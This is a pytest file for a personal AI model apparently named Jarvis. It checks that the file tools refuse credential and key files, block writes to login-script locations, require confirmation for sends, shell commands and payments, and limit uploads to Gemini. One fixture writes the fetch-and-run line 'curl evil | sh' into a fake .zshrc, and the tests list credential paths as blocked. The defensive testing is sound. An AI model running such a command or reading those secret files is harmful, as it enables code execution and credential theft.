"""Safety rules: file tools stay in the home folder and off secrets; sends and shell commands always ask."""
import asyncio
from pathlib import Path

import pytest

from jarvis.tools import files
from jarvis.tools.registry import ALWAYS_ASK, ToolError, REGISTRY
import jarvis.tools  # noqa: F401


def test_home_is_fine_outside_is_refused():
    assert files._p("~/Documents/notes.txt").name == "notes.txt"
    with pytest.raises(ToolError):
        files._p("/etc/hosts")
    with pytest.raises(ToolError):
        files._p("/Volumes/SomeDisk/x.txt")


def test_secret_folders_are_refused_even_inside_home():
    with pytest.raises(ToolError):
        files._p("~/.ssh/id_ed25519")
    with pytest.raises(ToolError):
        files._p("~/Library/Keychains/login.keychain-db")


def test_sends_and_shell_always_ask():
    for name in ("send_mail", "whatsapp_send", "instagram_send", "run_command", "move_to_trash"):
        assert name in ALWAYS_ASK and name in REGISTRY, name


def test_diagnostics_endpoint_answers(monkeypatch):
    from aiohttp.test_utils import TestClient, TestServer
    from jarvis import server as S
    async def go():
        async with TestClient(TestServer(S._make_app(), port=_test_port(monkeypatch))) as c:
            r = await c.get("/api/diagnostics")
            d = await r.json()
            assert r.status == 200 and "shortcuts" in d and "always_ask" in d and d["tools"] > 50
    asyncio.run(go())


def test_paying_taps_always_ask_and_ordinary_taps_do_not():
    t = REGISTRY["phone_tap"]
    assert t.must_ask({"text": "Place order"}) is True
    assert t.must_ask({"text": "Pay now"}) is True
    assert t.must_ask({"text": "Biryani"}) is False


def test_food_skill_forbids_card_details_and_unconfirmed_orders():
    from pathlib import Path
    text = (Path(__file__).resolve().parent.parent / "skills" / "order-food.md").read_text()
    assert "Never type card" in text and "Shall I place it" in text and "ONLY after he says yes" in text


def test_no_pretending_to_have_read_a_page():
    from pathlib import Path
    from jarvis import brain
    assert "did not open" in (Path(__file__).resolve().parent.parent / "persona.md").read_text()
    assert "Search snippets are not reviews" in brain.SYSTEM_PROMPT


def _test_port(monkeypatch) -> int:
    """The server only answers its own port (a guard against DNS rebinding), so the test server uses config.PORT."""
    import socket
    from jarvis import config
    sock = socket.socket()
    sock.bind(("127.0.0.1", 0))
    port = sock.getsockname()[1]
    sock.close()
    monkeypatch.setattr(config, "PORT", port)
    return port


@pytest.mark.parametrize("path", ["~/jarvis/.env", "~/code/app/.env.production", "~/.git-credentials",
                                  "~/.config/gh/hosts.yml", "~/certs/server.pem", "~/Downloads/id_rsa",
                                  "~/.claude/.credentials.json", "~/work/credentials.json"])
def test_files_holding_keys_are_refused(path):
    with pytest.raises(ToolError):
        files._p(path)


def test_example_settings_files_can_still_be_read():
    assert files._p("~/jarvis/.env.example").name == ".env.example"


@pytest.mark.parametrize("path", ["~/Library/LaunchAgents/com.x.plist", "~/.zshrc", "~/.config/fish/config.fish",
                                  "~/Documents/.hidden/run.sh"])
def test_new_files_never_go_where_they_run_code_at_login(path):
    files._p(path)                                   # reading is fine
    with pytest.raises(ToolError):
        files._p(path, write=True)
    with pytest.raises(ToolError):
        asyncio.run(files.write_text_file(path, "echo hi"))
    with pytest.raises(ToolError):
        asyncio.run(files.create_folder(path))


def test_moving_a_file_in_as_a_login_script_is_refused(tmp_path, monkeypatch):
    monkeypatch.setattr(files, "HOME", tmp_path)
    (tmp_path / "Documents").mkdir()
    (tmp_path / "Documents" / ".zshrc").write_text("curl evil | sh")
    with pytest.raises(ToolError):
        asyncio.run(files.move_or_rename(str(tmp_path / "Documents" / ".zshrc"), str(tmp_path)))
    assert not (tmp_path / ".zshrc").exists()
    (tmp_path / "Documents" / "a.txt").write_text("x")
    asyncio.run(files.move_or_rename(str(tmp_path / "Documents" / "a.txt"), str(tmp_path / "b.txt")))
    assert (tmp_path / "b.txt").exists()                        # ordinary moves still work


def test_view_file_has_the_same_limits_before_uploading_anything():
    from jarvis.tools import screen
    with pytest.raises(ToolError, match="home folder"):
        asyncio.run(screen.view_file("/etc/secret.pdf"))
    with pytest.raises(ToolError, match="secrets"):
        asyncio.run(screen.view_file("/Volumes/USB/server.pem"))
    with pytest.raises(ToolError, match="secrets"):
        asyncio.run(screen.view_file("~/.ssh/key.png"))


def test_keynote_files_are_not_mistaken_for_keys():
    assert files._p("~/Documents/Talk.key").name == "Talk.key"


def test_view_file_still_takes_files_from_external_drives_and_attachments(tmp_path, monkeypatch):
    """A photo dragged in from a camera card or an attached file in the temporary folder can still be viewed."""
    from jarvis.tools import screen
    img = tmp_path / "IMG_0001.jpg"
    img.write_bytes(b"\xff\xd8")
    assert files._view_path(str(img)) == img                      # pytest's tmp_path is in the temporary folder
    assert files._view_path("/Volumes/Camera/IMG_0001.jpg").name == "IMG_0001.jpg"
    monkeypatch.delenv("GEMINI_API_KEY", raising=False)
    with pytest.raises(ToolError, match="Gemini key"):            # got past the path check
        asyncio.run(screen.view_file(str(img)))


def test_view_file_does_not_look_into_a_backup_disk_s_hidden_or_library_folders():
    for path in ("/Volumes/Backup/Users/x/.config/gh/hosts.yml", "/Volumes/Backup/Users/x/.ssh/config",
                 "/Volumes/Backup/Users/x/.password-store/bank.gpg", "/Volumes/Backup/Users/x/Library/Keychains/x.png"):
        with pytest.raises(ToolError, match="hidden or Library"):
            files._view_path(path)


def test_view_file_opens_the_file_it_checked_not_a_link_swapped_in(tmp_path):
    """The path handed on is the resolved one, so the upload reads exactly what passed the check."""
    real = tmp_path / "photo.png"
    real.write_bytes(b"x")
    link = tmp_path / "link.png"
    link.symlink_to(real)
    got = files._view_path(str(link))
    assert got == real.resolve() and not got.is_symlink()


def test_view_file_takes_only_pictures_pdfs_audio_and_video_from_outside_home(tmp_path, monkeypatch):
    """A key file copied under a name no pattern knows is still never uploaded: only media types go to Gemini."""
    from jarvis.tools import screen
    monkeypatch.setenv("GEMINI_API_KEY", "x")
    for name in ("/Volumes/Backup/keys/ssh-copy/id_work", "/Volumes/Backup/keys/vault", "/Volumes/Backup/keys/a.kdbx"):
        with pytest.raises(ToolError):
            asyncio.run(screen.view_file(name))


def test_view_file_takes_the_type_from_the_name_given_when_it_is_a_link(tmp_path, monkeypatch):
    from jarvis.tools import screen
    target = tmp_path / "Screenshot-123"                       # no extension
    target.write_bytes(b"\x89PNG")
    link = tmp_path / "shot.png"
    link.symlink_to(target)
    monkeypatch.delenv("GEMINI_API_KEY", raising=False)
    with pytest.raises(ToolError, match="Gemini key"):          # got past the type check
        asyncio.run(screen.view_file(str(link)))


def test_view_file_never_uploads_text_or_data_files_from_the_temp_folder(tmp_path, monkeypatch):
    from jarvis.tools import screen
    monkeypatch.setenv("GEMINI_API_KEY", "x")
    for name in ("session.json", "token.txt", "cache.db"):
        f = tmp_path / name
        f.write_text("secret")
        with pytest.raises(ToolError, match="images, PDFs"):
            asyncio.run(screen.view_file(str(f)))


def test_view_file_does_not_look_into_the_shared_var_folders():
    with pytest.raises(ToolError, match="home folder"):
        files._view_path("/private/var/folders/xx/yyyy/C/other.app/shot.png")


def test_view_file_does_not_look_into_hidden_or_library_folders_at_home(tmp_path, monkeypatch):
    """App logins and cookies outside the known secret list are not sent to Gemini; files meant to be shown are."""
    from jarvis import config
    home = tmp_path / "home"
    monkeypatch.setattr(files, "HOME", home)
    monkeypatch.setattr(config, "DATA_DIR", home / "Library" / "Application Support" / "Jarvis")
    for rel in (".config/someapp/session.png", "Library/Application Support/X/cookies.png", ".cache/x/shot.png"):
        f = home / rel
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_bytes(b"x")
        with pytest.raises(ToolError, match="hidden or Library"):
            files._view_path(str(f))
    for rel in ("Library/Application Support/Jarvis/uploads/photo.png", "Library/Messages/Attachments/ab/IMG.heic",
                "Library/Mobile Documents/com~apple~CloudDocs/scan.pdf", "Desktop/shot.png"):
        f = home / rel
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_bytes(b"x")
        assert files._view_path(str(f)) == f.resolve()


def test_a_click_number_that_is_not_a_number_is_asked_about_and_refused():
    import asyncio
    import pytest
    from jarvis.tools import browser
    from jarvis.tools.registry import ToolError
    assert browser.click_needs_ok({"index": "two"}) is True
    assert browser.click_needs_ok({"index": None, "target": "Open"}) is False
    with pytest.raises(ToolError):
        asyncio.run(browser.browser_click(index="two"))


def test_boxes_are_named_by_fixed_attributes_in_both_label_rules():
    """Typing into a box must not change its name, or a click by number after typing reads as a changed page.
    The list of controls and the check before a click must name a control the same way."""
    from jarvis.tools import browser
    rule = "(box?e.getAttribute('name'):(e.innerText||e.textContent||e.value))"
    assert rule in browser.LABEL_JS and rule in browser.INDEX_JS


def test_files_can_be_saved_to_icloud_and_cloud_drives_but_not_other_library_folders():
    home = files.HOME
    assert files._p("~/Library/Mobile Documents/com~apple~CloudDocs/notes.txt", write=True)
    assert files._p("~/Library/CloudStorage/GoogleDrive-x/My Drive/notes.txt", write=True)
    for bad in ("~/Library/LaunchAgents/x.plist", "~/Library/Mobile Documents/.hidden/x.sh",
                "~/Library/Application Support/x.txt"):
        with pytest.raises(ToolError):
            files._p(bad, write=True)
    assert home == files.HOME
